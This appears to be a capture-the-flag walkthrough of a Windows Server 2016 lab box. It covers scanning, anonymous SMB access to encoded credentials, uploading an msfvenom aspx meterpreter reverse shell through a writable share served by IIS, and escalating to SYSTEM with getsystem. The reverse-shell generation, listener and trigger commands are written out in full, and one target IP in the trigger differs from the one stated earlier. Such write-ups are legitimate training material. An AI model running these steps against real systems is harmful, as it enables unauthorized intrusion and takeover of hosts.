## Scenario

> You have been assigned to a client that wants a penetration test conducted on an environment due to be released to production in seven days.
> 
> Scope of Work
> 
> The client requests that an engineer conducts an assessment of the provided virtual environment. The client has asked that minimal information be provided about the assessment, wanting the engagement conducted from the eyes of a malicious actor (black box penetration test). The client has asked that you secure two flags (no location provided) as proof of exploitation:
> 
> ```
> User.txt
> Root.txt
> ```
> 
> Additionally, the client has provided the following scope allowances:
> 
> ```
> Any tools or techniques are permitted in this engagement, however we ask that you attempt manual exploitation first
> Locate and note all vulnerabilities found
> Submit the flags discovered to the dashboard
> Only the IP address assigned to your machine is in scope
> Find and report ALL vulnerabilities (yes, there is more than one path to root)
> ```

Access via: `10.112.130.19`

## Initial Enumeration

### Initial Port Scan

A full port scan looked like it would take a while, so I ran a default scan against the top 1,000 ports in the meantime.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.112.130.19
[sudo] password for —REDACTED—:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 21:21 +0200
Nmap scan report for 10.112.130.19
Host is up (0.035s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host up) scanned in 5.74 seconds
```

### Service and Script Scan

With the open ports identified, I followed up with a version scan and Nmap's default scripts against them.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.112.130.19 -p80,135,139,445,3389 -sV -sC
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 21:22 +0200
Nmap scan report for 10.112.130.19
Host is up (0.035s latency).

PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Windows Server 2016 Standard Evaluation 14393 microsoft-ds
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=Relevant
| Not valid before: 2026-12-09T19:17:26
|_Not valid after:  2027-06-10T19:17:26
|_ssl-date: 2026-12-10T19:22:53+00:00; -1s from scanner time.
| rdp-ntlm-info:
|   Target_Name: RELEVANT
|   NetBIOS_Domain_Name: RELEVANT
|   NetBIOS_Computer_Name: RELEVANT
|   DNS_Domain_Name: Relevant
|   DNS_Computer_Name: Relevant
|   Product_Version: 10.0.14393
|_  System_Time: 2026-12-10T19:22:34+00:00
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery:
|   OS: Windows Server 2016 Standard Evaluation 14393 (Windows Server 2016 Standard Evaluation 6.3)
|   Computer name: Relevant
|   NetBIOS computer name: RELEVANT\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-10T11:22:38-08:00
| smb2-time:
|   date: 2026-12-10T19:22:34
|_  start_date: 2026-12-10T19:17:27
|_clock-skew: mean: 1h35m59s, deviation: 3h34m41s, median: -1s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 33.04 seconds
```

The host was almost certainly Windows Server 2016. I had a brief look at the web page on port 80 but didn't see anything of interest there.

### Full Port Scan

A scan of all 65,535 TCP ports came back and revealed three additional ports beyond the ones already found.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.112.130.19 -p-
[sudo] password for —REDACTED—:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 20:30 +0200
Stats: 0:02:31 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 63.68% done; ETC: 20:34 (0:01:26 remaining)
Nmap scan report for 10.112.130.19
Host is up (0.036s latency).
Not shown: 65527 filtered tcp ports (no-response)
PORT      STATE SERVICE
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
49663/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 168.19 seconds
```

### Investigating the Additional Ports

I ran a version scan against the new ports to see what was listening on them.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.112.130.19 -p49663,49667,49668 -sV
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 21:45 +0200
PORT      STATE SERVICE VERSION
49663/tcp open  http    Microsoft IIS httpd 10.0
49667/tcp open  msrpc   Microsoft Windows RPC
49668/tcp open  msrpc   Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 55.68 seconds

```

Seemed like port 49663 hosted an identical IIS server, but similarly, I did not find anything interesting there. 

## SMB Enumeration

### Listing Shares

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ smbclient -L //10.112.130.19 -N

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	nt4wrksv        Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.112.130.19 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

Alongside the usual administrative shares, there was a custom share, `nt4wrksv`. I tried connecting to it anonymously.

### Retrieving Credentials

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ smbclient //10.112.130.19/nt4wrksv -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Jul 26 00:46:04 2020
  ..                                  D        0  Sun Jul 26 00:46:04 2020
  passwords.txt                       A       98  Sat Jul 25 18:15:33 2020

		7735807 blocks of size 4096. 4860691 blocks available
smb: \> get passwords.txt
getting file \passwords.txt of size 98 as passwords.txt (0.7 KiloBytes/sec) (average 0.7 KiloBytes/sec)
smb: \>
```

The share held a single file, `passwords.txt`.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ cat passwords.txt
[User Passwords - Encoded]
Qm9iIC0gIVBAJCRXMHJEITEyMw==
QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk
```

The two lines looked like Base64, so I decoded each.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ echo Qm9iIC0gIVBAJCRXMHJEITEyMw== | base64 -d
Bob - !P@$$W0rD!123
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ echo QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk | base64 -d
Bill - Juw4nnaM4n420696969!$$$
```

This gave a pair of credentials: Bob with the password `!P@$$W0rD!123`, and Bill with the password `Juw4nnaM4n420696969!$$$`.

## Attempting Remote Desktop Access

Given the default RDP port was up, I tried both sets of credentials against it.

### RDP via xfreerdp

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ xfreerdp /u:bob /p:'!P@$$W0rD!123' /v:10.112.130.19 /dynamic-resolution /f
[21:32:37:163] [11146:00002b8a] [WARN][com.freerdp.client.common.cmdline] - [warn_credential_args]: Using /p is insecure
—SNIP—
Do you trust the above certificate? (Y/T/N)
[21:32:51:058] [11146:00002b8c] [ERROR][com.winpr.sspi.Kerberos] - [krb_log_context_encryption]: fn (Cannot find KDC for realm "INLANEFREIGHT.HTB" [-1765328230])
—SNIP—
[21:32:56:220] [11146:00002b8c] [ERROR][com.freerdp.core.nla] - [nla_recv_pdu]: Early User Auth active: FAILURE authorization result 0x00000005
[21:32:56:220] [11146:00002b8c] [ERROR][com.freerdp.core] - [nla_recv_pdu]: ERRCONNECT_ACCESS_DENIED [0x00020016]
```

That failed, so I tried Bill's credentials instead.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ xfreerdp /u:bill /p:'Juw4nnaM4n420696969!$$$' /v:10.112.130.19 /dynamic-resolution /f
[21:34:15:119] [11982:00002ece] [WARN][com.freerdp.client.common.cmdline] - [warn_credential_args]: Using /p is insecure
—SNIP—
[21:34:30:530] [11982:00002ed0] [WARN][com.freerdp.core.transport] - [transport_ssl_cb]: SSL error (where=SSL_CB_ALERT|SSL_CB_READ]{0x00004004}, ret=592 [fatal, internal error])
[21:34:30:530] [11982:00002ed0] [ERROR][com.freerdp.core] - [transport_ssl_cb]: ERRCONNECT_PASSWORD_CERTAINLY_EXPIRED [0x0002000F]
[21:34:30:530] [11982:00002ed0] [ERROR][com.freerdp.core.transport] - [transport_read_layer]: BIO_read returned an error: error:0A000438:SSL routines::tlsv1 alert internal error
```

This also failed.

### RDP via NetExec

Tried confirming the credentials with netexec against rdp. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ netexec rdp 10.112.130.19 -u 'Bob' -p '!P@$$W0rD!123'
RDP         10.112.130.19   3389   RELEVANT         [*] Windows 10 or Windows Server 2016 Build 14393 (name:RELEVANT) (domain:Relevant) (nla:True)
RDP         10.112.130.19   3389   RELEVANT         [-] Relevant\Bob:!P@$$W0rD!123 (CredSSP - Server verification failed!)

┌──(—REDACTED—㉿kali)-[~]
└─$ netexec rdp 10.112.130.19 -u 'Bill' -p 'Juw4nnaM4n420696969!$$$'
RDP         10.112.130.19   3389   RELEVANT         [*] Windows 10 or Windows Server 2016 Build 14393 (name:RELEVANT) (domain:Relevant) (nla:True)
RDP         10.112.130.19   3389   RELEVANT         [-] Relevant\Bill:Juw4nnaM4n420696969!$$$ (encoded_data must be a byte string, not NoneType)
```

Both attempts failed here as well.

## Initial Foothold

### Confirming Write Access to the Share

Back on the `nt4wrksv` share, I tested whether it allowed writing by uploading a blank file.

```shell
smb: \> put test.txt
putting file test.txt as \test.txt (0.0 kB/s) (average 0.0 kB/s)
smb: \> ls
  .                                   D        0  Fri Dec 11 20:32:43 2026
  ..                                  D        0  Fri Dec 11 20:32:43 2026
  passwords.txt                       A       98  Sat Jul 25 18:15:33 2020
  test.txt                            A        0  Fri Dec 11 20:32:43 2026

		7735807 blocks of size 4096. 4889521 blocks available
```

The file appeared in the listing, confirming the share was writable.

I hypothesised writing a reverse shell here, but for that to work I would have to find a way for the shell to be triggered. And after some enumeration, I found that the share and the files inside it could be interacted with via port 49663. 

![Browser showing passwords.txt served over the IIS instance on port 49663 under the nt4wrksv path.](./img/relevant-passwords-via-iis-port-49663.png)

### Generating and Delivering a Payload

Now, to see whether the files would be executed, I generated a payload for a reverse shell with msfvenom—as aspx, given what Wappalyzer revealed.

![Wappalyzer showing Microsoft ASP.NET, Windows Server and IIS 10.0 for the target web server.](./img/relevant-wappalyzer-aspnet-iis.png)

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ msfvenom -p windows/x64/meterpreter_reverse_tcp lhost=—REDACTED— lport=4444 -f aspx -o shell.aspx
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 262334 bytes
Final size of aspx file: 1325876 bytes
Saved as: shell.aspx
```

Then uploaded the payload onto the SMB share. 

```shell
smb: \> put shell.aspx
putting file shell.aspx as \shell.aspx (3425.4 kB/s) (average 2883.7 kB/s)
smb: \> ls
  .                                   D        0  Fri Dec 11 20:35:08 2026
  ..                                  D        0  Fri Dec 11 20:35:08 2026
  passwords.txt                       A       98  Sat Jul 25 18:15:33 2020
  shell.aspx                          A  1325876  Fri Dec 11 20:35:09 2026
  test.txt                            A        0  Fri Dec 11 20:32:43 2026

        7735807 blocks of size 4096. 4889860 blocks available
```

### Triggering the Payload and Catching a Shell

Propped up a listener using msfconsole's multi-handler listener. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ msfconsole -q
[*] Starting persistent handler(s)...
msf > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set payload windows/x64/meterpreter_reverse_tcp
payload => windows/x64/meterpreter_reverse_tcp
msf exploit(multi/handler) > set LHOST tun0
LHOST => —REDACTED—
msf exploit(multi/handler) > set LPORT 4444
LPORT => 4444
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on —REDACTED—:4444
```

With it up, all that remained was to trigger the shell. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ curl http://10.114.130.194:49663/nt4wrksv/shell.aspx
```

This ended up working, with the multi-handler listener receiving a meterpreter shell. 

```shell
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on —REDACTED—:4444
[*] Meterpreter session 1 opened (—REDACTED—:4444 -> 10.114.130.194:49811) at 2026-12-11 20:37:41 +0200

meterpreter >
```

With that, I searched for the user flag. 

```shell
meterpreter > search -f user.txt
Found 1 result...
=================

Path                           Size (bytes)  Modified (UTC)
----                           ------------  --------------
c:\Users\Bob\Desktop\user.txt  35            2020-07-25 18:24:43 +0300

meterpreter > cat "c:\Users\Bob\Desktop\user.txt"
—REDACTED—
```

#### User Flag

**Answer:** `—REDACTED—`

## Privilege Escalation

Given I had a meterpreter shell, I tried the `getsystem` command to see whether I could escalate privileges to SYSTEM trivially.

```shell
meterpreter > getsystem
...got system via technique 5 (Named Pipe Impersonation (PrintSpooler variant)).
```

It ended up working. The account apparently had `SeImpersonatePrivilege` privileges, and meterpreter used [Named Pipe Impersonation ](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/named-pipe-client-impersonation.html), and specifically the PrintSpooler variant, for privilege escalation. 

I then searched for the root flag. 

```shell
meterpreter > search -f root.txt
Found 2 results...
==================

Path                                                      Size (bytes)  Modified (UTC)
----                                                      ------------  --------------
c:\Documents and Settings\Administrator\Desktop\root.txt  35            2020-07-25 18:25:02 +0300
c:\Users\Administrator\Desktop\root.txt

meterpreter > cat "c:\Users\Administrator\Desktop\root.txt"
—REDACTED—
```

### Root Flag

**Answer:** `—REDACTED—`
